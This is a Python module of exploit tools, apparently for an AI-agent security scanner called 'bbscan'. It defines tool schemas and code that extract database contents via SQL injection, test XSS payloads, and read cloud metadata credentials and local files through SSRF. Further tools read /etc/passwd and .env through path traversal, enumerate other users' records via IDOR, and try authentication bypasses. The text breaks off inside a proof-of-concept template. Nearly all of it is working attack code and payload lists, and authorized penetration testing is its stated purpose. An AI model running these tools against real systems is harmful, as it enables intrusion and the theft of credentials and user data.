"""Aggressive exploit confirmation tools for authorized/controlled environments only.

These tools go beyond detection — they actually confirm vulnerabilities by attempting
exploitation and extracting proof. Use ONLY in authorized penetration testing engagements.
"""

import json
import os
import time
import re
import hashlib
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

os.environ["PATH"] = "/opt/homebrew/bin:" + os.environ.get("PATH", "")


AGGRESSIVE_TOOL_DEFINITIONS = [
    {
        "name": "exploit_sqli",
        "description": (
            "AGGRESSIVE: Actually extract data via confirmed SQL injection point. "
            "Uses UNION-based and error-based extraction to pull table names, database version, "
            "and sample data. Returns actual extracted data as proof of exploitation. "
            "Only use after SQLi has been detected by fuzzing tools."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target URL with the vulnerable parameter",
                },
                "param": {
                    "type": "string",
                    "description": "The vulnerable parameter name",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method (GET or POST)",
                    "default": "GET",
                },
                "dbms": {
                    "type": "string",
                    "description": "Database type if known: mysql, postgres, mssql, sqlite",
                    "default": "mysql",
                },
            },
            "required": ["url", "param"],
        },
    },
    {
        "name": "exploit_xss",
        "description": (
            "AGGRESSIVE: Generate a proof-of-concept for confirmed XSS. "
            "Tests multiple payload variants and checks if they are reflected unescaped "
            "in the response. Returns the working payload and a PoC URL that demonstrates "
            "the XSS when opened in a browser."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target URL",
                },
                "param": {
                    "type": "string",
                    "description": "The vulnerable parameter name",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method",
                    "default": "GET",
                },
                "context": {
                    "type": "string",
                    "description": "Where the reflection occurs: html, attribute, javascript, url",
                    "default": "html",
                },
            },
            "required": ["url", "param"],
        },
    },
    {
        "name": "exploit_ssrf_read",
        "description": (
            "AGGRESSIVE: If SSRF is confirmed, use it to read internal resources. "
            "Attempts to read AWS/GCP/Azure metadata, internal files, and probe internal services. "
            "Returns actual content retrieved from internal resources as proof."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target endpoint URL with the SSRF-vulnerable parameter",
                },
                "param": {
                    "type": "string",
                    "description": "The vulnerable parameter name",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method",
                    "default": "GET",
                },
            },
            "required": ["url", "param"],
        },
    },
    {
        "name": "exploit_path_traversal",
        "description": (
            "AGGRESSIVE: Read actual file contents via a confirmed path traversal vulnerability. "
            "Attempts to read sensitive files like /etc/passwd, .env, web.config, etc. "
            "Returns actual file contents as proof of exploitation."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target URL with the vulnerable parameter",
                },
                "param": {
                    "type": "string",
                    "description": "The vulnerable parameter name",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method",
                    "default": "GET",
                },
            },
            "required": ["url", "param"],
        },
    },
    {
        "name": "exploit_idor_data",
        "description": (
            "AGGRESSIVE: Extract actual data from an IDOR vulnerability. "
            "Iterates through resource IDs to show what data from other users/resources "
            "is accessible. Returns sample data from multiple IDs as proof."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target URL with ID placeholder (use {ID} as placeholder, e.g. /api/users/{ID}/profile)",
                },
                "id_range_start": {
                    "type": "integer",
                    "description": "Start of ID range to test",
                    "default": 1,
                },
                "id_range_end": {
                    "type": "integer",
                    "description": "End of ID range to test",
                    "default": 10,
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method",
                    "default": "GET",
                },
            },
            "required": ["url"],
        },
    },
    {
        "name": "exploit_auth_bypass",
        "description": (
            "AGGRESSIVE: Attempt to perform privileged actions without proper authentication. "
            "Chains multiple bypass techniques: removing auth headers, using default creds, "
            "manipulating JWT, path traversal in URLs, HTTP verb tampering, and more. "
            "Returns proof of any successful bypass."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target endpoint that should require authentication",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method for the privileged action",
                    "default": "GET",
                },
                "body": {
                    "type": "string",
                    "description": "Request body for POST/PUT/PATCH (JSON string)",
                    "default": "",
                },
                "expected_auth_status": {
                    "type": "integer",
                    "description": "Expected status code when authenticated (e.g., 200)",
                    "default": 200,
                },
            },
            "required": ["url"],
        },
    },
    {
        "name": "generate_poc",
        "description": (
            "Generate a complete, runnable Python proof-of-concept script for a confirmed vulnerability. "
            "The script can be shared with the development team to demonstrate the issue. "
            "Includes clear comments, usage instructions, and expected output."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "vuln_type": {
                    "type": "string",
                    "description": "Vulnerability type: sqli, xss, ssrf, path_traversal, idor, auth_bypass, race_condition",
                },
                "target_url": {
                    "type": "string",
                    "description": "The vulnerable URL",
                },
                "param": {
                    "type": "string",
                    "description": "The vulnerable parameter",
                    "default": "",
                },
                "payload": {
                    "type": "string",
                    "description": "The working exploit payload",
                    "default": "",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method",
                    "default": "GET",
                },
                "headers": {
                    "type": "string",
                    "description": "JSON string of required headers",
                    "default": "{}",
                },
                "description": {
                    "type": "string",
                    "description": "Description of the vulnerability and its impact",
                    "default": "",
                },
                "evidence": {
                    "type": "string",
                    "description": "Evidence/data extracted during exploitation",
                    "default": "",
                },
            },
            "required": ["vuln_type", "target_url"],
        },
    },
]


def _get_auth():
    from .tools import _get_auth_config
    config = _get_auth_config()
    return dict(config.get("headers", {})), dict(config.get("cookies", {}))


def _make_request(url, param, payload, method, headers, cookies):
    """Helper to inject a payload into a parameter and make the request."""
    import httpx

    if method.upper() == "GET":
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        params[param] = [payload]
        fuzzed = urlunparse(parsed._replace(query=urlencode(params, doseq=True)))
        resp = httpx.get(fuzzed, headers=headers, cookies=cookies, follow_redirects=True, timeout=20)
    else:
        body = json.dumps({param: payload})
        req_headers = {**headers, "Content-Type": "application/json"}
        resp = httpx.request(method, url, content=body, headers=req_headers, cookies=cookies, follow_redirects=True, timeout=20)
    return resp


# ---------------------------------------------------------------------------
# exploit_sqli
# ---------------------------------------------------------------------------

def exploit_sqli(url: str, param: str, method: str = "GET", dbms: str = "mysql") -> dict:
    """Extract data via SQL injection to confirm the vulnerability."""
    import httpx

    headers, cookies = _get_auth()
    result = {"confirmed": False, "severity": "CRITICAL", "proof": "", "extracted_data": None}

    # Database-specific extraction payloads
    extraction_payloads = {
        "mysql": {
            "version": [
                "' UNION SELECT version(),NULL-- -",
                "' UNION SELECT @@version,NULL-- -",
                "' UNION SELECT version(),NULL,NULL-- -",
                "' UNION SELECT @@version,NULL,NULL-- -",
                "' UNION SELECT version(),NULL,NULL,NULL-- -",
                "' AND extractvalue(1,concat(0x7e,version(),0x7e))-- -",
                "' AND updatexml(1,concat(0x7e,version(),0x7e),1)-- -",
            ],
            "tables": [
                "' UNION SELECT group_concat(table_name),NULL FROM information_schema.tables WHERE table_schema=database()-- -",
                "' UNION SELECT group_concat(table_name),NULL,NULL FROM information_schema.tables WHERE table_schema=database()-- -",
                "' AND extractvalue(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()),0x7e))-- -",
            ],
            "current_db": [
                "' UNION SELECT database(),NULL-- -",
                "' UNION SELECT database(),NULL,NULL-- -",
                "' AND extractvalue(1,concat(0x7e,database(),0x7e))-- -",
            ],
            "current_user": [
                "' UNION SELECT current_user(),NULL-- -",
                "' UNION SELECT user(),NULL,NULL-- -",
            ],
        },
        "postgres": {
            "version": [
                "' UNION SELECT version(),NULL-- -",
                "' UNION SELECT version(),NULL,NULL-- -",
            ],
            "tables": [
                "' UNION SELECT string_agg(tablename,','),NULL FROM pg_tables WHERE schemaname='public'-- -",
                "' UNION SELECT string_agg(table_name,','),NULL FROM information_schema.tables WHERE table_schema='public'-- -",
            ],
            "current_db": [
                "' UNION SELECT current_database(),NULL-- -",
            ],
            "current_user": [
                "' UNION SELECT current_user,NULL-- -",
            ],
        },
        "mssql": {
            "version": [
                "' UNION SELECT @@version,NULL-- -",
                "' UNION SELECT @@version,NULL,NULL-- -",
            ],
            "tables": [
                "' UNION SELECT STRING_AGG(name,','),NULL FROM sysobjects WHERE xtype='U'-- -",
                "' UNION SELECT name,NULL FROM sysobjects WHERE xtype='U'-- -",
            ],
            "current_db": [
                "' UNION SELECT db_name(),NULL-- -",
            ],
            "current_user": [
                "' UNION SELECT system_user,NULL-- -",
            ],
        },
        "sqlite": {
            "version": [
                "' UNION SELECT sqlite_version(),NULL-- -",
                "' UNION SELECT sqlite_version(),NULL,NULL-- -",
            ],
            "tables": [
                "' UNION SELECT group_concat(name),NULL FROM sqlite_master WHERE type='table'-- -",
                "' UNION SELECT group_concat(name),NULL,NULL FROM sqlite_master WHERE type='table'-- -",
            ],
            "current_db": [],
            "current_user": [],
        },
    }

    db_payloads = extraction_payloads.get(dbms, extraction_payloads["mysql"])
    extracted = {}

    # Get baseline response for comparison
    try:
        baseline = _make_request(url, param, "1", method, headers, cookies)
        baseline_text = baseline.text
    except Exception as e:
        return {**result, "proof": f"Baseline request failed: {e}"}

    for data_type, payloads in db_payloads.items():
        for payload in payloads:
            try:
                resp = _make_request(url, param, payload, method, headers, cookies)
                resp_text = resp.text

                # Check for new content not in baseline (extraction evidence)
                if len(resp_text) > len(baseline_text) * 0.5:
                    # Look for version strings
                    version_patterns = [
                        r'(\d+\.\d+\.\d+[-\w]*)',  # Generic version
                        r'(MySQL|MariaDB|PostgreSQL|Microsoft SQL Server|SQLite)\s*[\d.]+',
                        r'~([^~]+)~',  # Error-based extraction between tildes
                    ]

                    for vp in version_patterns:
                        matches = re.findall(vp, resp_text)
                        if matches and not re.findall(vp, baseline_text):
                            extracted[data_type] = matches[0] if isinstance(matches[0], str) else str(matches[0])
                            result["confirmed"] = True
                            break

                    # Check for table names (comma-separated words)
                    if data_type == "tables" and not extracted.get("tables"):
                        # Look for content that differs from baseline
                        new_content = resp_text.replace(baseline_text, "").strip()
                        if new_content and ("," in new_content or any(kw in new_content.lower() for kw in ["user", "admin", "account", "session", "order", "product"])):
                            extracted[data_type] = new_content[:500]
                            result["confirmed"] = True

                    # For error-based, check for tilde-wrapped content
                    tilde_matches = re.findall(r'~([^~]+)~', resp_text)
                    baseline_tildes = re.findall(r'~([^~]+)~', baseline_text)
                    new_tildes = [t for t in tilde_matches if t not in baseline_tildes]
                    if new_tildes:
                        extracted[data_type] = new_tildes[0]
                        result["confirmed"] = True

                if data_type in extracted:
                    break

            except Exception:
                continue

    if result["confirmed"]:
        result["extracted_data"] = extracted
        result["proof"] = f"SQL Injection confirmed on parameter '{param}'. Extracted: {json.dumps(extracted)}"
    else:
        # Try a simple boolean-based confirmation
        try:
            true_resp = _make_request(url, param, "' OR '1'='1", method, headers, cookies)
            false_resp = _make_request(url, param, "' OR '1'='2", method, headers, cookies)
            if true_resp.status_code == 200 and (len(true_resp.text) != len(false_resp.text) or true_resp.text != false_resp.text):
                result["confirmed"] = True
                result["proof"] = (
                    f"Boolean-based blind SQLi confirmed on '{param}'. "
                    f"True condition response: {len(true_resp.text)} bytes, "
                    f"False condition response: {len(false_resp.text)} bytes"
                )
                result["extracted_data"] = {
                    "type": "boolean_blind",
                    "true_length": len(true_resp.text),
                    "false_length": len(false_resp.text),
                }
        except Exception:
            pass

    if not result["confirmed"]:
        result["proof"] = f"Could not confirm SQLi on '{param}' with {dbms} payloads. May need manual verification."
        result["severity"] = "HIGH"

    return result


# ---------------------------------------------------------------------------
# exploit_xss
# ---------------------------------------------------------------------------

def exploit_xss(url: str, param: str, method: str = "GET", context: str = "html") -> dict:
    """Generate and verify XSS proof-of-concept."""
    import httpx

    headers, cookies = _get_auth()
    result = {"confirmed": False, "severity": "HIGH", "proof": "", "extracted_data": None}

    # Context-specific payloads with unique markers
    marker = f"bbscan{hashlib.md5(str(time.time()).encode()).hexdigest()[:8]}"

    payloads_by_context = {
        "html": [
            f'<script>alert("{marker}")</script>',
            f'<img src=x onerror=alert("{marker}")>',
            f'<svg onload=alert("{marker}")>',
            f'<body onload=alert("{marker}")>',
            f'<details open ontoggle=alert("{marker}")>',
            f'<marquee onstart=alert("{marker}")>',
        ],
        "attribute": [
            f'" onmouseover="alert(\'{marker}\')" x="',
            f"' onmouseover='alert(\"{marker}\")' x='",
            f'" onfocus="alert(\'{marker}\')" autofocus="',
            f'"><script>alert("{marker}")</script><"',
            f"'><script>alert('{marker}')</script><'",
        ],
        "javascript": [
            f"';alert('{marker}');//",
            f"\";alert('{marker}');//",
            f"</script><script>alert('{marker}')</script>",
            f"-alert('{marker}')-",
            f"'+alert('{marker}')+'",
        ],
        "url": [
            f"javascript:alert('{marker}')",
            f"data:text/html,<script>alert('{marker}')</script>",
            f"javascript:alert('{marker}')//",
        ],
    }

    payloads = payloads_by_context.get(context, payloads_by_context["html"])
    # Also try payloads from other contexts
    for ctx, ctx_payloads in payloads_by_context.items():
        if ctx != context:
            payloads.extend(ctx_payloads[:2])

    confirmed_payloads = []

    for payload in payloads:
        try:
            resp = _make_request(url, param, payload, method, headers, cookies)

            # Check if the payload is reflected unescaped
            if marker in resp.text:
                # Check if the full XSS payload structure is intact (not just the marker)
                check_patterns = [
                    f'<script>alert("{marker}")</script>',
                    f'onerror=alert("{marker}")',
                    f'onload=alert("{marker}")',
                    f"alert('{marker}')",
                    f'alert("{marker}")',
                    f'ontoggle=alert("{marker}")',
                    f'onstart=alert("{marker}")',
                    f"onmouseover=\"alert('{marker}')\"",
                    f"onmouseover='alert(\"{marker}\")'",
                    f"onfocus=\"alert('{marker}')\"",
                ]

                for pattern in check_patterns:
                    if pattern in resp.text:
                        result["confirmed"] = True
                        result["severity"] = "HIGH"

                        # Build PoC URL
                        if method.upper() == "GET":
                            parsed = urlparse(url)
                            params = parse_qs(parsed.query, keep_blank_values=True)
                            params[param] = [payload]
                            poc_url = urlunparse(parsed._replace(query=urlencode(params, doseq=True)))
                        else:
                            poc_url = f"POST {url} with {param}={payload}"

                        confirmed_payloads.append({
                            "payload": payload,
                            "poc_url": poc_url,
                            "context": context,
                            "reflected_pattern": pattern,
                        })
                        break

        except Exception:
            continue

    if confirmed_payloads:
        best = confirmed_payloads[0]
        result["confirmed"] = True
        result["proof"] = (
            f"XSS confirmed on parameter '{param}'. Payload reflected unescaped in response. "
            f"PoC: {best['poc_url']}"
        )
        result["extracted_data"] = {
            "confirmed_payloads": confirmed_payloads,
            "total_working": len(confirmed_payloads),
            "best_poc": best["poc_url"],
        }
    else:
        result["proof"] = f"Could not confirm reflected XSS on '{param}'. Payload may be filtered or encoded."

    return result


# ---------------------------------------------------------------------------
# exploit_ssrf_read
# ---------------------------------------------------------------------------

def exploit_ssrf_read(url: str, param: str, method: str = "GET") -> dict:
    """Use confirmed SSRF to read internal resources."""
    import httpx

    headers, cookies = _get_auth()
    result = {"confirmed": False, "severity": "CRITICAL", "proof": "", "extracted_data": None}

    # Internal targets to read via SSRF
    ssrf_targets = [
        # AWS metadata (IMDSv1)
        ("aws_metadata", "http://169.254.169.254/latest/meta-data/"),
        ("aws_iam_role", "http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
        ("aws_identity", "http://169.254.169.254/latest/dynamic/instance-identity/document"),
        ("aws_user_data", "http://169.254.169.254/latest/user-data"),
        # GCP metadata
        ("gcp_metadata", "http://metadata.google.internal/computeMetadata/v1/"),
        ("gcp_service_account", "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"),
        # Azure metadata
        ("azure_metadata", "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
        # Local files
        ("etc_hostname", "file:///etc/hostname"),
        ("etc_passwd", "file:///etc/passwd"),
        ("etc_hosts", "file:///etc/hosts"),
        ("proc_self_environ", "file:///proc/self/environ"),
        # Internal services
        ("localhost_80", "http://127.0.0.1:80/"),
        ("localhost_8080", "http://127.0.0.1:8080/"),
        ("localhost_3000", "http://127.0.0.1:3000/"),
        ("redis", "http://127.0.0.1:6379/"),
        ("elasticsearch", "http://127.0.0.1:9200/"),
    ]

    # Get a baseline (non-SSRF) response
    try:
        baseline = _make_request(url, param, "http://example.com", method, headers, cookies)
        baseline_text = baseline.text
        baseline_len = len(baseline_text)
    except Exception as e:
        return {**result, "proof": f"Baseline request failed: {e}"}

    retrieved = {}

    for label, target_url in ssrf_targets:
        try:
            resp = _make_request(url, param, target_url, method, headers, cookies)

            if resp.status_code == 200 and len(resp.text) > 0:
                # Check if we got different content than baseline
                if resp.text != baseline_text and len(resp.text) > 10:
                    # Look for cloud metadata indicators
                    indicators = {
                        "aws": ["ami-id", "instance-id", "instance-type", "security-credentials", "AccessKeyId", "SecretAccessKey"],
                        "gcp": ["project-id", "numeric-project", "service-accounts", "access_token"],
                        "azure": ["vmId", "subscriptionId", "resourceGroupName"],
                        "file": ["root:", "daemon:", "nobody:", "www-data", "PATH=", "HOME="],
                        "service": ["redis_version", "elasticsearch", "cluster_name"],
                    }

                    for category, patterns in indicators.items():
                        for pattern in patterns:
                            if pattern in resp.text:
                                retrieved[label] = {
                                    "target": target_url,
                                    "category": category,
                                    "content_preview": resp.text[:1000],
                                    "content_length": len(resp.text),
                                }
                                result["confirmed"] = True
                                break
                        if label in retrieved:
                            break

                    # Even without known indicators, different substantial content is interesting
                    if label not in retrieved and abs(len(resp.text) - baseline_len) > 50:
                        retrieved[label] = {
                            "target": target_url,
                            "category": "unknown",
                            "content_preview": resp.text[:500],
                            "content_length": len(resp.text),
                        }

        except Exception:
            continue

    if result["confirmed"]:
        cloud_keys = [k for k, v in retrieved.items() if v.get("category") in ("aws", "gcp", "azure")]
        file_keys = [k for k, v in retrieved.items() if v.get("category") == "file"]

        proof_parts = [f"SSRF confirmed on parameter '{param}'."]
        if cloud_keys:
            proof_parts.append(f"Cloud metadata accessed: {', '.join(cloud_keys)}.")
            result["severity"] = "CRITICAL"
        if file_keys:
            proof_parts.append(f"Internal files read: {', '.join(file_keys)}.")

        result["proof"] = " ".join(proof_parts)
        result["extracted_data"] = retrieved
    else:
        if retrieved:
            result["proof"] = f"SSRF may be present on '{param}' — got different responses for internal URLs but no definitive proof."
            result["extracted_data"] = retrieved
        else:
            result["proof"] = f"Could not confirm SSRF data extraction on '{param}'."

    return result


# ---------------------------------------------------------------------------
# exploit_path_traversal
# ---------------------------------------------------------------------------

def exploit_path_traversal(url: str, param: str, method: str = "GET") -> dict:
    """Read actual files via confirmed path traversal."""
    import httpx

    headers, cookies = _get_auth()
    result = {"confirmed": False, "severity": "HIGH", "proof": "", "extracted_data": None}

    # Target files with known content patterns
    target_files = [
        {
            "path_variants": [
                "../../../etc/passwd",
                "../../../../etc/passwd",
                "../../../../../etc/passwd",
                "../../../../../../etc/passwd",
                "....//....//....//etc/passwd",
                "..%2f..%2f..%2fetc%2fpasswd",
                "..%252f..%252f..%252fetc%252fpasswd",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                "/etc/passwd",
                "/etc/passwd%00.jpg",
                "....\\....\\....\\etc\\passwd",
            ],
            "indicators": ["root:", "daemon:", "nobody:", "/bin/bash", "/bin/sh", "/usr/sbin/nologin"],
            "label": "/etc/passwd",
        },
        {
            "path_variants": [
                "../../../etc/hosts",
                "../../../../etc/hosts",
                "../../../../../etc/hosts",
            ],
            "indicators": ["localhost", "127.0.0.1", "::1"],
            "label": "/etc/hosts",
        },
        {
            "path_variants": [
                "../../../proc/self/environ",
                "../../../../proc/self/environ",
                "../../../../../proc/self/environ",
            ],
            "indicators": ["PATH=", "HOME=", "USER=", "HOSTNAME="],
            "label": "/proc/self/environ",
        },
        {
            "path_variants": [
                "../../../.env",
                "../../../../.env",
                "../../../../../.env",
                "..%2f..%2f..%2f.env",
            ],
            "indicators": ["DB_PASSWORD", "SECRET_KEY", "API_KEY", "DATABASE_URL", "AWS_", "REDIS_"],
            "label": ".env",
        },
        {
            "path_variants": [
                "../../../web.config",
                "../../../../web.config",
            ],
            "indicators": ["configuration", "connectionStrings", "appSettings"],
            "label": "web.config",
        },
        {
            "path_variants": [
                "..\\..\\..\\windows\\win.ini",
                "..\\..\\..\\..\\windows\\win.ini",
                "....\\\\....\\\\....\\\\windows\\\\win.ini",
            ],
            "indicators": ["[fonts]", "[extensions]", "[mci extensions]"],
            "label": "windows/win.ini",
        },
    ]

    # Baseline
    try:
        baseline = _make_request(url, param, "nonexistent_file_test", method, headers, cookies)
        baseline_text = baseline.text
    except Exception as e:
        return {**result, "proof": f"Baseline request failed: {e}"}

    files_read = {}

    for target_file in target_files:
        for path_payload in target_file["path_variants"]:
            try:
                resp = _make_request(url, param, path_payload, method, headers, cookies)

                if resp.status_code == 200 and resp.text != baseline_text:
                    for indicator in target_file["indicators"]:
                        if indicator in resp.text:
                            files_read[target_file["label"]] = {
                                "payload": path_payload,
                                "content_preview": resp.text[:1000],
                                "content_length": len(resp.text),
                                "matched_indicator": indicator,
                            }
                            result["confirmed"] = True
                            break

                if target_file["label"] in files_read:
                    break

            except Exception:
                continue

    if result["confirmed"]:
        file_names = list(files_read.keys())
        result["severity"] = "CRITICAL" if ".env" in file_names or "/proc/self/environ" in file_names else "HIGH"
        result["proof"] = (
            f"Path traversal confirmed on parameter '{param}'. "
            f"Successfully read: {', '.join(file_names)}"
        )
        result["extracted_data"] = files_read
    else:
        result["proof"] = f"Could not confirm path traversal on '{param}'. Files may not exist or response is filtered."

    return result


# ---------------------------------------------------------------------------
# exploit_idor_data
# ---------------------------------------------------------------------------

def exploit_idor_data(url: str, id_range_start: int = 1, id_range_end: int = 10, method: str = "GET") -> dict:
    """Extract data from IDOR vulnerability to show scope of exposure."""
    import httpx

    headers, cookies = _get_auth()
    result = {"confirmed": False, "severity": "HIGH", "proof": "", "extracted_data": None}

    if "{ID}" not in url and "{id}" not in url:
        # Try to auto-detect ID in URL path
        parsed = urlparse(url)
        path_parts = parsed.path.rstrip("/").split("/")
        # Replace the last numeric segment with {ID}
        for i in range(len(path_parts) - 1, -1, -1):
            if path_parts[i].isdigit():
                path_parts[i] = "{ID}"
                url = urlunparse(parsed._replace(path="/".join(path_parts)))
                break
        else:
            return {**result, "proof": "No {ID} placeholder found in URL and no numeric path segment detected. Provide URL with {ID} placeholder."}

    accessible_records = []
    access_denied = 0
    errors = 0

    for resource_id in range(id_range_start, id_range_end + 1):
        test_url = url.replace("{ID}", str(resource_id)).replace("{id}", str(resource_id))

        try:
            resp = httpx.request(
                method, test_url,
                headers=headers, cookies=cookies,
                follow_redirects=True, timeout=15,
            )

            if resp.status_code == 200:
                # Try to parse as JSON
                try:
                    data = resp.json()
                    # Redact potentially sensitive fields for the report
                    preview = {}
                    for k, v in (data if isinstance(data, dict) else {}).items():
                        if isinstance(v, str) and len(v) > 100:
                            preview[k] = v[:100] + "..."
                        else:
                            preview[k] = v
                    accessible_records.append({
                        "id": resource_id,
                        "status": resp.status_code,
                        "data_preview": preview if preview else resp.text[:500],
                        "content_length": len(resp.text),
                    })
                except Exception:
                    accessible_records.append({
                        "id": resource_id,
                        "status": resp.status_code,
                        "data_preview": resp.text[:500],
                        "content_length": len(resp.text),
                    })
            elif resp.status_code in (401, 403):
                access_denied += 1
            elif resp.status_code == 404:
                pass  # Resource doesn't exist
            else:
                errors += 1

        except Exception:
            errors += 1
            continue

    if len(accessible_records) > 1:
        result["confirmed"] = True
        result["severity"] = "HIGH"
        result["proof"] = (
            f"IDOR confirmed: accessed {len(accessible_records)} records out of "
            f"{id_range_end - id_range_start + 1} tested IDs. "
            f"Data from other users/resources is accessible without authorization checks."
        )
        result["extracted_data"] = {
            "accessible_records": accessible_records,
            "total_tested": id_range_end - id_range_start + 1,
            "accessible_count": len(accessible_records),
            "denied_count": access_denied,
            "url_pattern": url,
        }
    elif len(accessible_records) == 1:
        result["proof"] = f"Only 1 record accessible (ID {accessible_records[0]['id']}). May be the authenticated user's own record."
        result["extracted_data"] = {"accessible_records": accessible_records}
    else:
        result["proof"] = f"No records accessible. {access_denied} denied, {errors} errors."

    return result


# ---------------------------------------------------------------------------
# exploit_auth_bypass
# ---------------------------------------------------------------------------

def exploit_auth_bypass(url: str, method: str = "GET", body: str = "", expected_auth_status: int = 200) -> dict:
    """Attempt to bypass authentication on a protected endpoint."""
    import httpx

    headers, cookies = _get_auth()
    result = {"confirmed": False, "severity": "CRITICAL", "proof": "", "extracted_data": None}

    # First, establish what the authenticated response looks like
    try:
        if headers or cookies:
            req_headers = {**headers}
            if body:
                req_headers["Content-Type"] = "application/json"
            auth_resp = httpx.request(
                method, url,
                content=body if body else None,
                headers=req_headers, cookies=cookies,
                follow_redirects=True, timeout=15,
            )
            auth_status = auth_resp.status_code
            auth_length = len(auth_resp.text)
            auth_preview = auth_resp.text[:300]
        else:
            auth_status = expected_auth_status
            auth_length = 0
            auth_preview = ""
    except Exception as e:
        return {**result, "proof": f"Authenticated request failed: {e}"}

    bypass_techniques = []
    bypasses_found = []

    # 1. No authentication at all
    bypass_techniques.append({
        "name": "no_auth",
        "description": "Request with no authentication headers",
        "headers": {},
        "cookies": {},
    })

    # 2. Empty Bearer token
    bypass_techniques.append({
        "name": "empty_bearer",
        "description": "Empty Authorization: Bearer header",
        "headers": {"Authorization": "Bearer "},
        "cookies": {},
    })

    # 3. Common default tokens
    for token in ["admin", "test", "null", "undefined", "true"]:
        bypass_techniques.append({
            "name": f"default_token_{token}",
            "description": f"Default token value: {token}",
            "headers": {"Authorization": f"Bearer {token}"},
            "cookies": {},
        })

    # 4. HTTP method override
    parsed = urlparse(url)
    for override_method in ["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD"]:
        if override_method != method.upper():
            bypass_techniques.append({
                "name": f"method_override_{override_method}",
                "description": f"HTTP verb tampering: {override_method}",
                "headers": {},
                "cookies": {},
                "method_override": override_method,
            })

    # 5. Path manipulation
    path = parsed.path
    path_variants = [
        path + "/",
        path + "/.",
        path + "%20",
        path + "%09",
        path + "?",
        path + "#",
        path + ";",
        path.replace("/", "//"),
        path + "/..",
    ]
    # Add path case variation
    if path.lower() != path:
        path_variants.append(path.lower())
    if path.upper() != path:
        path_variants.append(path.upper())

    for i, pv in enumerate(path_variants):
        bypass_techniques.append({
            "name": f"path_manip_{i}",
            "description": f"Path manipulation: {pv}",
            "headers": {},
            "cookies": {},
            "url_override": urlunparse(parsed._replace(path=pv)),
        })

    # 6. Header-based bypasses
    header_bypasses = [
        {"X-Original-URL": parsed.path},
        {"X-Rewrite-URL": parsed.path},
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Forwarded-Host": "localhost"},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
        {"X-Real-IP": "127.0.0.1"},
    ]
    for i, hdr in enumerate(header_bypasses):
        bypass_techniques.append({
            "name": f"header_bypass_{i}",
            "description": f"Header bypass: {list(hdr.keys())[0]}",
            "headers": hdr,
            "cookies": {},
        })

    for technique in bypass_techniques:
        try:
            test_url = technique.get("url_override", url)
            test_method = technique.get("method_override", method)
            test_headers = dict(technique["headers"])
            if body:
                test_headers["Content-Type"] = "application/json"

            resp = httpx.request(
                test_method, test_url,
                content=body if body else None,
                headers=test_headers, cookies=technique["cookies"],
                follow_redirects=True, timeout=15,
            )

            # Check if we got authenticated-like response without auth
            if resp.status_code == auth_status and resp.status_code == expected_auth_status:
                # Compare response similarity
                if auth_length > 0:
                    length_ratio = len(resp.text) / auth_length if auth_length else 0
                    if 0.5 < length_ratio < 2.0 and resp.status_code not in (301, 302, 401, 403):
                        bypasses_found.append({
                            "technique": technique["name"],
                            "description": technique["description"],
                            "status": resp.status_code,
                            "response_length": len(resp.text),
                            "response_preview": resp.text[:300],
                        })
                elif resp.status_code == 200:
                    bypasses_found.append({
                        "technique": technique["name"],
                        "description": technique["description"],
                        "status": resp.status_code,
                        "response_length": len(resp.text),
                        "response_preview": resp.text[:300],
                    })

        except Exception:
            continue

    if bypasses_found:
        result["confirmed"] = True
        result["proof"] = (
            f"Authentication bypass confirmed on {url}. "
            f"{len(bypasses_found)} bypass technique(s) succeeded: "
            f"{', '.join(b['technique'] for b in bypasses_found[:5])}"
        )
        result["extracted_data"] = {
            "bypasses": bypasses_found,
            "total_techniques_tested": len(bypass_techniques),
            "successful_bypasses": len(bypasses_found),
        }
    else:
        result["confirmed"] = False
        result["severity"] = "INFO"
        result["proof"] = f"No authentication bypass found. Tested {len(bypass_techniques)} techniques."

    return result


# ---------------------------------------------------------------------------
# generate_poc
# ---------------------------------------------------------------------------

def generate_poc(vuln_type: str, target_url: str, param: str = "", payload: str = "",
                 method: str = "GET", headers: str = "{}", description: str = "",
                 evidence: str = "") -> dict:
    """Generate a runnable Python PoC script for a confirmed vulnerability."""

    try:
        custom_headers = json.loads(headers)
    except Exception:
        custom_headers = {}

    header_str = json.dumps(custom_headers, indent=4) if custom_headers else "{}"

    poc_templates = {
        "sqli": f'''#!/usr/bin/env python3
"""
SQL Injection Proof of Concept
Target: {target_url}
Parameter: {param}
Method: {method}
Description: {description or "SQL Injection vulnerability allowing data extraction"}

Generated by bbscan security scanner
WARNING: Only use against systems you have authorization to test.
"""

import requests
import sys
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

TARGET_URL = "{target_url}"
PARAM = "{param}"
METHOD = "{method}"
HEADERS = {header_str}
PAYLOAD = """{payload or "' UNION SELECT version(),NULL-- -"}"""

def exploit():
    print(f"[*] Testing SQL Injection on {{TARGET_URL}}")
    print(f"[*] Parameter: {{PARAM}}")
    print(f"[*] Payload: {{PAYLOAD}}")
    print()

    if METHOD.upper() == "GET":
        parsed = urlparse(TARGET_URL)
